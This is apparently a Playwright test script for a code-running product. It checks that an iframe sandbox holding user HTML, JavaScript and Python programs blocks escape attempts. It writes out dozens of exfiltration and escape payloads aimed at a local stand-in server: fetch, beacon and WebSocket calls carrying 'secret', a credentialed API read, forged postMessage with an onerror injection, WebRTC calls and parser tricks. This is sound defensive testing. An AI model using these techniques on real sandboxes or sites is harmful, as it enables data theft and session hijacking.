/*
 * Tries to break out of the frame that programs of Re:Search run in, in a real browser: node --import tsx kit/escape.mts
 * [chromium|firefox|webkit] [only those with this in their name]. It needs Playwright with that browser, and the
 * libraries from build.mjs. Every try goes for a server that counts what reaches it, for the page around the frame, or
 * for somewhere else to be. The programs in front of them show that the room still lets them run. Then the same for
 * pages opened from Drive ("file …"), which anyone may have written: see packages/core/src/page-lock.ts.
 */
import dgram from "node:dgram";
import { existsSync, readFileSync } from "node:fs";
import http from "node:http";
import { createRequire } from "node:module";
import path from "node:path";
import process from "node:process";
import { fileURLToPath } from "node:url";
import type { CodeLang } from "@gleamsuite/core";
import { buildPage, oneFile } from "@gleamsuite/core/code-run";
import { PYTHON_VERSION } from "@gleamsuite/core/code-python";
import { lockPage, pagePolicy } from "@gleamsuite/core/page-lock";
import { ROOM } from "../src/lib/frames";

const here = path.dirname(fileURLToPath(import.meta.url));
const [engine = "chromium", only = ""] = process.argv.slice(2);
/** The page around the frame, and the server that nothing may reach. */
const HOME = "http://127.0.0.1:4601";
/** Stands for a server of its own for each. */
const E = "http://127.0.0.1:4602";

const PROGRAMS: Record<string, [CodeLang, string]> = {
  plain: ["html", `<!doctype html><title>A</title><body style="background:#def"><button onclick="n.textContent=+n.textContent+1">+</button><b id=n>0</b><script>localStorage.hi=1;localStorage.setItem("best","5");console.log("stored",localStorage.getItem("best"),localStorage.hi,localStorage.length,Object.keys(localStorage).join());alert("Hello")</script>`],
  three: ["js", `// Cube
const s=new THREE.Scene(),c=new THREE.PerspectiveCamera(50,innerWidth/innerHeight,.1,100),r=new THREE.WebGLRenderer({antialias:true});
c.position.z=4;r.setSize(innerWidth,innerHeight);document.body.append(r.domElement);s.background=new THREE.Color(0x224466);
const m=new THREE.Mesh(new THREE.BoxGeometry(),new THREE.MeshNormalMaterial());s.add(m);new THREE.OrbitControls(c,r.domElement);
function t(){m.rotation.y+=.02;r.render(s,c);requestAnimationFrame(t)}t();`],
  module: ["html", `<!doctype html><title>M</title><body><script type="importmap">{"imports":{"three":"https://unpkg.com/three/build/three.module.js"}}</script><script type="module">
import * as THREE from "three";
import { OrbitControls } from "three/addons/controls/OrbitControls.js";
console.log(typeof THREE.Scene, typeof OrbitControls);
await new Promise(r=>setTimeout(r,50));
document.body.textContent="awaited";
</script>`],
  react: ["jsx", `import React, { useState } from "react";
export default function App() { const [n, set] = useState<number>(0);
  return <button className="m-8 flex items-center gap-2 rounded-xl bg-blue-600 px-4 py-2 text-white" onClick={() => set(n + 1)}>Tapped {n}</button>; }`],
  tw3: ["html", `<!doctype html><title>T</title><script src="https://cdn.tailwindcss.com"></script><script>tailwind.config={theme:{extend:{colors:{brand:{500:"#ff0066"}}}}}</script><body class="min-h-screen bg-brand-500 flex items-center justify-center"><p class="text-4xl text-white">Hi</p>`],
  chart: ["html", `<!doctype html><title>C</title><canvas id=c></canvas><script src="https://cdn.jsdelivr.net/npm/chart.js"></script><script>new Chart(document.getElementById("c"),{type:"bar",data:{labels:["a","b"],datasets:[{data:[1,2]}]}});console.log("chart ok")</script>`],
  d3m: ["html", `<!doctype html><title>D</title><body><script>console.log(d3.max([1,4,2]), typeof Matter.Engine.create)</script>`],
  loop: ["html", `<!doctype html><title>L</title><body>x<script>
let i=0;
while(true) i++;
</script>`],
  error: ["html", `<!doctype html><title>E</title><body>x<script>
const a = 1;
placeAple();
</script>`],
  deep: ["html", `<!doctype html>
<html>
<head>
<title>Deep</title>
</head>
<body>x
<script>
const a = 1;
notThere();
</script>
</body></html>`],
  reject: ["html", `<!doctype html><title>E</title><body>x<script>
setTimeout(async()=>{
 null.x;
},100);
</script>`],
  page: ["html", `<!doctype html><title>P</title><link rel="preconnect" href="${E}/static"><link href="https://fonts.googleapis.com/css2?family=Inter" rel="stylesheet"><style>p{color:red}</style><p id=p>x</p><iframe src="${E}/f"></iframe><button id=b onclick="tap()">b</button><a id=l href="javascript:console.log('link '+inner.length)">l</a><script>
const inner = "<p class=q>a < b</p>";
p.innerHTML = inner;
console.log("shows " + p.textContent + p.children.length + document.links.length);
function tap() {
  gone();
}
l.click();
b.click();
</script>`],
  blank: ["html", `<!doctype html><title>E</title><body><script>1</script>`],
  store2: ["js", `let hits = 0;\nfor (const f of [()=>document.cookie, ()=>parent.document.title, ()=>top.location.href, ()=>indexedDB.open("x"), ()=>navigator.serviceWorker.register("/x.js"), ()=>window.open("${E}/open"), ()=>window.frameElement.id, ()=>history.pushState(0,"","/m")]) { try { console.log(String(f)+" -> "+String(f())); } catch (e) { console.log(String(f)+" !! "+e.name); } }\ndocument.body.textContent="x"`],
};
/** The same in Python, which reaches the browser by its module "js". */
const PYTHON: Record<string, string> = {
  "python prints": `# Sums\nimport math, sys\nprint("a", math.floor(2.5))\nprint("careful", file=sys.stderr)\nprint(sum(range(10)))`,
  "python error": `x = 1\n\ndef f():\n    return x / 0\n\nprint("before")\nf()`,
  "python syntax": `x = 1\ny = = 2`,
  "python missing": `import requests`,
  "python input": `name = input("Who?")`,
};
const PYTHON_TRIES: Record<string, string> = {
  "python urllib": `import urllib.request\nurllib.request.urlopen("${E}/u").read()`,
  "python fetch": `import js\nawait js.fetch("${E}/f")`,
  "python real fetch": `import js\nawait js.WorkerGlobalScope.prototype.fetch.call(js.self, "${E}/f?d=secret")`,
  "python api": `import js\nr = await js.WorkerGlobalScope.prototype.fetch.call(js.self, "http://127.0.0.1:4601/api/me")\nprint("GOT", await r.text())`,
  "python xhr": `import js\nx = js.XMLHttpRequest.new()\nx.open("GET", "${E}/x", False)\nx.send()`,
  "python ws": `import js\njs.WebSocket.new("ws://127.0.0.1:4602/ws")`,
  "python import": `from pyodide.code import run_js\nawait run_js("import('${E}/i.js')")`,
  "python files": `import js\nfor f in ["../../../api/me", "/api/me", "frame.html", "x.whl?d=secret"]:\n    try:\n        r = await js.fetch(f); print("GOT", await r.text())\n    except Exception as e: print(type(e).__name__)\n    js.postMessage(js.JSON.parse('{"t":"want","n":77,"file":"' + f + '"}'))`,
  "python forged": `import js\njs.postMessage(js.JSON.parse('{"t":"picture","data":"x\\\\" onerror=alert(1)"}'))\njs.postMessage(js.JSON.parse('{"t":"text","text":"<img src=${E}/img>"}'))`,
  "python worker": `import js, asyncio\nfrom pyodide.ffi import to_js\ncode = "fetch('${E}/w').catch(()=>{});import('${E}/w3.js').catch(()=>{});try{importScripts('${E}/w2.js')}catch(e){};postMessage('inside')"\nw = js.Worker.new(js.URL.createObjectURL(js.Blob.new(to_js([code]))))\nawait asyncio.sleep(1)\nprint("started")`,
};

/** Each tries to reach E, this page, or another one. */
const TRIES: Record<string, string> = {
  fetch: `fetch("${E}/fetch?d=secret").catch(()=>{})`, nocors: `fetch("${E}/nc",{mode:"no-cors",method:"POST",body:"x"}).catch(()=>{})`, xhr: `var x=new XMLHttpRequest();x.open("GET","${E}/xhr");x.send()`,
  api: `fetch("http://127.0.0.1:4601/api/me",{credentials:"include"}).then(r=>r.text()).then(t=>console.log("GOT "+t)).catch(()=>{})`,
  ws: `new WebSocket("ws://127.0.0.1:4602/ws")`, beacon: `navigator.sendBeacon("${E}/beacon","x")`, es: `new EventSource("${E}/es")`, img: `new Image().src="${E}/img"`, css: `document.head.insertAdjacentHTML("beforeend","<style>body{background:url(${E}/css)}</style>")`,
  sheet: `document.head.insertAdjacentHTML("beforeend","<link rel=stylesheet href=${E}/sheet>")`, prefetch: `for(const r of["prefetch","preload","prerender","modulepreload","dns-prefetch","preconnect"])document.head.insertAdjacentHTML("beforeend","<link rel="+r+" as=script href=${E}/"+r+">")`,
  script: `document.body.append(Object.assign(document.createElement("script"),{src:"${E}/script"}))`, imp: `import("${E}/imp.js").catch(()=>{})`, font: `new FontFace("a","url(${E}/font)").load().catch(()=>{})`,
  location: `location.href="${E}/location?d=secret"`, replace: `location.replace("${E}/replace")`, meta: `document.head.insertAdjacentHTML("beforeend",'<meta http-equiv=refresh content="0;url=${E}/meta">')`,
  link: `var a=document.createElement("a");a.href="${E}/link";document.body.append(a);a.click()`, blank: `var a=document.createElement("a");a.href="${E}/blank";a.target="_blank";document.body.append(a);a.click()`, top: `var a=document.createElement("a");a.href="${E}/top";a.target="_top";document.body.append(a);a.click()`,
  blanks: `const link=()=>Object.assign(document.createElement("a"),{href:"${E}/b",target:"_blank"});link().click();link().dispatchEvent(new MouseEvent("click"));const r=document.body.appendChild(document.createElement("p")).attachShadow({mode:"closed"});const l=link();l.onclick=e=>e.stopPropagation();r.append(l);l.click();document.body.append(l);l.click();const s=document.createElementNS("http://www.w3.org/2000/svg","a");s.setAttribute("href","${E}/s");s.setAttribute("target","x");document.body.append(s);s.dispatchEvent(new MouseEvent("click",{bubbles:true}))`,
  form: `document.body.insertAdjacentHTML("beforeend","<form action=${E}/form><input name=a value=1></form>");document.forms[0].submit()`,
  frame: `var f=document.createElement("iframe");f.src="${E}/frame";document.body.append(f)`,
  inner: `var f=document.createElement("iframe");f.srcdoc="<script>parent.postMessage('INNER RUNS '+typeof RTCPeerConnection,'*')<\\/script>";addEventListener("message",e=>console.log(e.data));document.body.append(f)`,
  shadow: `var h=document.createElement("div");document.body.append(h);var r=h.attachShadow({mode:"closed"});addEventListener("message",e=>console.log(e.data));var f=document.createElement("iframe");f.srcdoc="<script>parent.postMessage('INNER RUNS '+typeof RTCPeerConnection,'*')<\\/script>";r.append(f)`,
  template: `document.body.insertAdjacentHTML("beforeend","<div><template shadowrootmode=open></template></div>");var d=new DOMParser().parseFromString("<iframe srcdoc=\\"<script>parent.postMessage('INNER RUNS','*')<\\/script>\\"></iframe>","text/html");addEventListener("message",e=>console.log(e.data));document.body.append(document.adoptNode(d.body.firstChild))`,
  rtc: `console.log("rtc "+typeof RTCPeerConnection+typeof webkitRTCPeerConnection)`,
  worker: `var w=new Worker(URL.createObjectURL(new Blob(["fetch('${E}/worker').catch(()=>{});try{importScripts('${E}/ws.js')}catch(e){};postMessage('worker runs')"])));w.onmessage=e=>console.log(e.data)`,
  blobnav: `location.href=URL.createObjectURL(new Blob(["<script>fetch('${E}/blobnav');location='${E}/blobnav2'<\\/script>"],{type:"text/html"}))`,
  datanav: `location.href="data:text/html,<script>fetch('${E}/datanav');location='${E}/datanav2'<\\/script>"`,
  jsurl: `location.href="javascript:location='${E}/jsurl'"`,
  audio: `new Audio("${E}/audio").play().catch(()=>{})`, svg: `document.body.insertAdjacentHTML("beforeend","<svg><image href=${E}/svgimg /><use href=${E}/svguse#a /></svg>")`,
  ping: `var a=document.createElement("a");a.href="#x";a.ping="${E}/ping";document.body.append(a);a.click()`,
  open: `var w=window.open("${E}/wopen");`, 
  hint: `for(const [i,make] of [
  h=>document.head.insertAdjacentHTML("beforeend",h),h=>{document.body.innerHTML+=h},h=>{const l=document.createElement("LINK");l.setAttribute("rel","preconnect");l.setAttribute("href","${E}/a");document.head.append(l)},
  h=>{const l=document.createElementNS("http://www.w3.org/1999/xhtml","x:link");l.setAttribute("rel","preconnect");l.setAttribute("href","${E}/b");document.head.append(l)},
  h=>document.head.append(document.createRange().createContextualFragment(h)),h=>document.head.append(new DOMParser().parseFromString(h,"text/html").querySelector("link")),
  h=>{const t=document.createElement("template");t.innerHTML=h;document.head.append(t.content)},h=>document.body.setHTMLUnsafe(h),h=>document.head.append(Document.parseHTMLUnsafe(h).querySelector("link")),
  h=>{const r=document.body.appendChild(document.createElement("div")).attachShadow({mode:"open"});r.innerHTML=h},
  h=>{RegExp.prototype.exec=()=>null},h=>{RegExp.prototype[Symbol.replace]=(r,s)=>s},h=>{String.prototype.replace=function(){return String(this)};document.head.insertAdjacentHTML("beforeend",h)},
  h=>{Function.prototype.call=function(...a){this.apply?.(a[0],[h]);return Reflect.apply(this,a[0],a.slice(1))};document.head.insertAdjacentHTML("beforeend",h)},
  h=>{const l=document.createElement("iframe");document.body.append(l);const d=l.contentDocument;const k=d.createElement("link");k.rel="preconnect";k.href="${E}/c";document.head.append(k)},
  h=>{const x=new XMLHttpRequest();x.responseType="document";x.open("GET",URL.createObjectURL(new Blob([h],{type:"text/html"})));x.onload=()=>document.head.append(x.response.querySelector("link"));x.send()},
  h=>{location.href="javascript:'<body>"+h+"'"}
].entries())try{make("<link rel=preconnect href=${E}/"+i+">")}catch(e){}`,
  hintwrite: `document.open();document.write("<li");document.write("nk rel=preconnect href=${E}/w>");document.write("<link/rel=preconnect href='${E}/>' title=x>");document.close()`,
  docwrite: `document.open();document.write("<img src=${E}/dw><script>fetch('${E}/dw2')<\\/script>");document.close()`,
};

const CALL = `<script>try{var p=new RTCPeerConnection({iceServers:[{urls:"stun:127.0.0.1:4602"},{urls:"turn:127.0.0.1:4602?transport=tcp",username:"typed",credential:"x"}]});p.createDataChannel("x");p.createOffer().then(o=>p.setLocalDescription(o));console.log("GOT a call")}catch(e){console.log("no call")}</script>`;
const HINT = `<link rel=preconnect href=${E}/hint><link rel=dns-prefetch href=${E}/hint>`;
/** Uploaded pages: ones that have to work, with what has to come of it, and ones that hide a tag where it might be overlooked. */
const FILES: Record<string, [string, RegExp]> = {
  call: [`<!doctype html><title>x</title>${CALL}`, /no call/],
  "call without a head": [CALL, /no call/],
  "hint in a script": [`<svg><script><p>${HINT}</p></script></svg><script>console.log("on")</script>`, /on/],
  "hint in a title": [`<svg><title><p>${HINT}</title></svg><textarea></textarea>${HINT}<script>console.log("on")</script>`, /on/],
  "hint in an attribute": [`<b title="<script>">${HINT}<i title="</script>"></i><script>console.log("on")</script>`, /on/],
  "hint after a comment": [`<script><!--<script></script><textarea></script>--></script>${HINT}</textarea><!-->${HINT}<!--->${HINT}<script>console.log("on")</script>`, /on/],
  "hint in data": [`<svg><script type="x"><p>${HINT}</script></svg><script type="application/json" id=j>{"a":"<b>"}</script><script>console.log(JSON.parse(document.getElementById("j").textContent).a)</script>`, /<b>/],
  "frame in the page": [`<iframe id=f srcdoc="<script>parent.postMessage('INNER RUNS','*')</script>"></iframe><script>var f=document.getElementById("f")||frames[0];console.log(f?"INNER RUNS":"none");addEventListener("message",e=>console.log(e.data))</script>`, /none/],
  handler: [`<body onload="console.log('loaded '+typeof RTCPeerConnection)"><a id=a href="javascript:console.log('link '+1)">x</a><script>addEventListener("load",()=>a.click())</script>`, /loaded undefined[^]*link 1/],
  mistake: [`<!doctype html><title>x</title><script>\nplaceAple()</script>`, /told:[^|]*placeAple/],
  module: [`<script type="module">const {x}=await Promise.resolve({x:4});console.log("module "+x)</script>`, /module 4/],
  old: [`<html><head><script language="JavaScript"><!--\nconsole.log("old é ✓")\n//--></script></head>`, /old é ✓/],
};

/** What has to come out of each program. */
const SAYS: Record<string, RegExp> = {
  plain: /log:stored 5 1 2 (?:best,hi|hi,best)/,
  // The machines of the test have no graphics for Firefox: there it is enough that the library says so.
  three: engine === "firefox" ? /picture|WebGL context/ : /picture/,
  module: /log:function function/,
  react: /stands$/,
  tw3: /stands$/,
  chart: /log:chart ok/,
  d3m: /log:4 function/,
  loop: /error:This loop does not end, so it was stopped @3/,
  error: /error:ReferenceError:[^]*placeAple[^]* @3/,
  deep: /error:ReferenceError:[^]*notThere[^]* @9/,
  reject: /error:TypeError/,
  page: /log:shows a < b11 [^]*error:ReferenceError:[^]*gone[^]* @6.*log:link 20/,
  blank: /stands EMPTY/,
  "python prints": /log:careful \| stands$/,
  "python error": /error:ZeroDivisionError: division by zero @4/,
  "python syntax": /error:SyntaxError: [^|]* @2/,
  "python missing": /error:ModuleNotFoundError: .*requests.* @1/,
  "python input": /error:RuntimeError: input\(\) does not work here.* @1/,
  store2: /document\.cookie !!|document\.cookie -> /,
};
/** What none may have reached: the page around it, its account, its cookies, or a frame without the rules. */
const WRONG = /GOT |INNER RUNS|PRIVATE|secret-title|session=|rtc (?!undefinedundefined)/;

const hits: string[] = [];
/** Each try goes for a server of its own, so it is known which of them got there. */
function evil(name: string): http.Server {
  const server = http.createServer((q, r) => (hits.push(`${name} ${q.url}`), r.end("x")));
  server.on("connection", () => hits.push(`${name} with a connection`));
  server.on("upgrade", (q, socket) => (hits.push(`${name} ws ${q.url}`), socket.destroy()));
  return server;
}
const kinds: Record<string, string> = { ".mjs": "text/javascript", ".wasm": "application/wasm", ".js": "text/javascript", ".html": "text/html" };
const home = http.createServer((q, r) => {
  if (q.url === "/kit/frame.html") r.setHeader("content-security-policy", ROOM);
  if (q.url!.startsWith("/kit/python/")) r.setHeader("access-control-allow-origin", "*");
  if (q.url!.startsWith("/kit/")) {
    const file = path.join(here, "../public", path.normalize(q.url!));
    return existsSync(file) ? r.setHeader("content-type", kinds[path.extname(file)] ?? "text/plain").end(readFileSync(file)) : r.writeHead(404).end();
  }
  if (q.url!.startsWith("/api")) return r.end("PRIVATE");
  const file = files[Number(q.url!.split("/file/")[1])];
  if (file) return r.setHeader("content-security-policy", pagePolicy(`${HOME}/kit/`)).setHeader("content-type", "text/html; charset=utf-8").end(lockPage(file.text));
  // As strict as the phone app is, which lets no script in that it did not name.
  r.setHeader("content-security-policy", "script-src 'self' 'nonce-abc' 'strict-dynamic'; frame-src 'self'");
  r.setHeader("set-cookie", "session=1").setHeader("content-type", "text/html").end("<!doctype html><title>secret-title</title><body>");
});

type Told = { t: string; text?: string; line?: number; empty?: boolean };
const { [engine as "chromium"]: kind } = createRequire(import.meta.url)("playwright") as typeof import("playwright");
const list = [
  ...Object.entries(PROGRAMS).map(([name, [lang, text]]) => ({ name, lang, text, tries: false })),
  ...[PYTHON, PYTHON_TRIES].flatMap((all) => Object.entries(all).map(([name, text]) => ({ name, lang: "py" as const, text, tries: all === PYTHON_TRIES }))),
  ...Object.entries(TRIES).map(([name, js]) => ({ name, lang: "html" as const, text: `<!doctype html><title>x</title><body>x<script>\n${js}\n</script>`, tries: true })),
]
  .map((p, i) => ({ ...p, port: 4700 + i, text: p.text.replaceAll("127.0.0.1:4602", `127.0.0.1:${4700 + i}`) }))
  .filter((p) => p.name.includes(only));
/** The libraries as they are put into a page that is saved. */
const inline = (id: string) => readFileSync(path.join(here, `../public/kit/${id}.js`), "utf8");
const files = [
  ...Object.entries(FILES).map(([name, [text, says]]) => ({ name, text, says })),
  ...["plain", "react", "tw3", "chart", "d3m", "module"].map((name) => ({ name: `saved ${name}`, text: oneFile({ lang: PROGRAMS[name]![0], text: PROGRAMS[name]![1], name, inline }).doc!, says: { plain: /stored/, chart: /chart ok/, d3m: /4 function/, module: /function function/ }[name] ?? /^(?!.*told)/ })),
  ...Object.entries(TRIES).map(([name, js]) => ({ name: `try ${name}`, text: `<!doctype html><title>x</title><body>x<script>\n${js}\n</script>`, says: null })),
]
  .map((p, i) => ({ ...p, name: `file ${p.name}`, port: 4850 + i, text: p.text.replaceAll("127.0.0.1:4602", `127.0.0.1:${4850 + i}`) }))
  .filter((p) => p.name.includes(only));
/** Calls between browsers go by UDP, which the servers above do not hear. */
for (const p of files) dgram.createSocket("udp4").on("message", () => hits.push(`${p.name} with a call`)).bind(p.port);
await Promise.all([home.listen(4601), ...[...list, ...files].map((p) => evil(p.name).listen(p.port))].map((s) => new Promise((go) => s.once("listening", go))));
const browser = await kind.launch(engine === "chromium" ? { args: ["--use-angle=swiftshader", "--enable-unsafe-swiftshader"] } : engine === "firefox" ? { firefoxUserPrefs: { "webgl.force-enabled": true, "webgl.disabled": false } } : {});
let failed = 0;
const left = [...list];
await Promise.all(
  [0, 1, 2, 3, 4, 5].map(async () => {
    const context = await browser.newContext({ viewport: { width: 700, height: 500 } });
    const page = await context.newPage();
    for (let one = left.shift(); one; one = left.shift()) {
      let opened = 0;
      const more = () => void opened++;
      await page.goto(HOME);
      context.on("page", more);
      // One for every way in which a browser may count lines: see kit/frame.html.
      const docs = [0, 1, 2, 3, 4, 5, 6].map((at) => buildPage({ lang: one.lang, text: one.text, name: one.name, kit: `${HOME}/kit/`, report: true, at }).doc!);
      const told = await page.evaluate(
        async ([docs, ms, folder]) => {
          const frame = document.createElement("iframe");
          frame.setAttribute("sandbox", "allow-scripts allow-pointer-lock");
          frame.style.cssText = "width:600px;height:400px";
          const told: Told[] = [];
          addEventListener("message", (e) => {
            // A page that was just left has no window any more.
            if (e.source !== frame.contentWindow && !(e.source === null && e.data.t === "left")) return void told.push({ t: "log", text: `INNER RUNS ${String(e.data)}` });
            if (e.data.t === "ready") frame.contentWindow!.postMessage({ doc: docs[e.data.at] }, "*");
            else if (e.data.t === "want") {
              // As RunFrame.tsx does it, and only by a name that is one.
              if (!/^[\w-][\w.+-]{0,120}\.(?:whl|zip|wasm|json)$/.test(e.data.file)) return void frame.contentWindow!.postMessage({ n: e.data.n, data: null }, "*");
              fetch(folder + e.data.file).then((r) => (r.ok ? r.arrayBuffer() : null)).then((data) => frame.contentWindow!.postMessage({ n: e.data.n, data }, "*"));
            } else told.push({ t: e.data.t, text: e.data.text, line: e.data.line, empty: e.data.empty });
          });
          frame.src = "/kit/frame.html";
          document.body.append(frame);
          for (let i = 0; i < ms / 100 && !told.some((m) => m.t === "stands" || (folder && m.t === "error")); i++) await new Promise((r) => setTimeout(r, 100));
          await new Promise((r) => setTimeout(r, 400));
          return told;
        },
        [docs, one.lang === "py" ? 30_000 : one.tries ? 2_200 : 7_000, one.lang === "py" ? `/kit/python/${PYTHON_VERSION}/` : ""] as const,
      );
      context.off("page", more);
      const said = told.map((m) => `${m.t}${m.text ? `:${m.text}` : ""}${m.line ? ` @${m.line}` : ""}${m.empty ? " EMPTY" : ""}`).join(" | ");
      const good = !WRONG.test(said) && !opened && page.url() === `${HOME}/` && (one.tries || SAYS[one.name]!.test(said));
      if (!good) failed++;
      console.log(good ? "ok  " : "FAIL", one.tries ? "try" : "run", one.name, good && !process.env.SHOW ? "" : `\n     ${opened ? `${opened} windows, ` : ""}${page.url()} ${said.slice(0, 1_500)}`);
    }
  }),
);
const rest = files.map((file, at) => ({ ...file, at }));
await Promise.all(
  [0, 1, 2, 3, 4, 5].map(async () => {
    for (let one = rest.shift(); one; one = rest.shift()) {
      const context = await browser.newContext({ viewport: { width: 700, height: 500 } });
      const page = await context.newPage();
      const said: string[] = [];
      let opened = 0;
      page.on("console", (m) => said.push(m.text()));
      await page.goto(HOME);
      context.on("page", () => void opened++);
      const told = await page.evaluate(async (src) => {
        const told: string[] = [];
        const frame = document.createElement("iframe");
        frame.setAttribute("sandbox", "allow-scripts");
        addEventListener("message", (e) => told.push(e.source !== frame.contentWindow ? `INNER RUNS ${String(e.data)}` : e.data?.gsPageError ? `told:${e.data.gsPageError}` : "its own message"));
        // As PageViewer.tsx does it: a page may load once.
        let loads = 0;
        frame.onload = () => void (++loads === 2 && (frame.src = "about:blank"));
        frame.src = src;
        document.body.append(frame);
        await new Promise((r) => setTimeout(r, 2_200));
        return told;
      }, `/file/${one.at}`);
      // What the browser itself notes about something it blocked can quote the page.
      const all = [...said.filter((s) => !/Content.Security.Policy|sandbox|Refused/i.test(s)), ...told].join(" | ");
      const good = !WRONG.test(all) && !opened && page.url() === `${HOME}/` && (one.says?.test(all) ?? true);
      if (!good) failed++;
      console.log(good ? "ok  " : "FAIL", one.name, good && !process.env.SHOW ? "" : `\n     ${opened ? `${opened} windows, ` : ""}${page.url()} ${all.slice(0, 1_500)}`);
      await context.close();
    }
  }),
);
await browser.close();
if (hits.length) failed++;
console.log(hits.length ? `FAIL reached the server: ${hits.join(", ")}` : `ok   nothing reached the server`);
console.log(`${engine}: ${list.length + files.length} pages, ${failed ? `${failed} wrong` : "all as they should be"}`);
process.exit(failed ? 1 : 0);
